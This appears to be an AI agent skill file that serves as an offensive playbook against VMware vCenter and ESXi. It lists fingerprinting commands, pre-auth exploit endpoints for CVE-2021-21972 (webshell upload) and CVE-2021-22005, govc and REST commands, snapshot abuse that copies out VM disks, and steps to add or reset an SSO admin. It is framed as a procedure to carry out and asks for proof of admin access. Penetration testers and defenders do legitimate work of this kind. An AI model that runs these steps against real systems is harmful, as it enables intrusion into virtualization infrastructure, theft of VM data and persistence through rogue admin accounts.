---
name: vmware-vcenter
description: vCenter/ESXi: CVE chain, SSO, API, snapshots, shell
---

# VMware vCenter and ESXi

## Fingerprint

- `curl -sk https://<host>/ui/` shows the vSphere version; `/sdk` is the
  SOAP endpoint; `/rest/com/vmware/cis/session` answers on vCenter.
- ESXi: `https://<host>/ui`, `/sdk`, `/host`; `nmap -p 443,902,5480`.

## Pre-auth paths

- CVE-2021-21972 (vCenter upload): POST to
  `/ui/vropspluginui/rest/services/uploadova` with a file writes into a
  web-served directory -> webshell.
- CVE-2021-22005 (analytics upload): POST to
  `/analytics/telemetry/ph/api/hyper/send?_c=&_i=` -> arbitrary write.
- CVE-2022-22954 (vROPS SSTI), CVE-2022-22960 (priv esc).

## With credentials

- `export GOVC_URL=https://host GOVC_USERNAME=u GOVC_PASSWORD=p
  GOVC_INSECURE=1`; then `govc ls /`, `govc find -type m`,
  `govc object.collect`.
- REST: `curl -sk -X POST https://host/rest/com/vmware/cis/session -u
  user:pass` -> `vmware-api-session-id`.
- Snapshot abuse: `govc snapshot.create -vm <vm> pwn` then
  `govc datastore.download` the vmdk and mount it to read the disk.
- ESXi shell: enable SSH via the Host Client, then `vim-cmd` commands.

## Post-exploit

- vCenter SSO: `vmafd-cli` / `sso-config` from the appliance console can
  reset or add an SSO admin.
- Create a new admin user and grant the role; verify with `govc`.

## Output

Version, the path used, proof of admin access, and one command showing it.
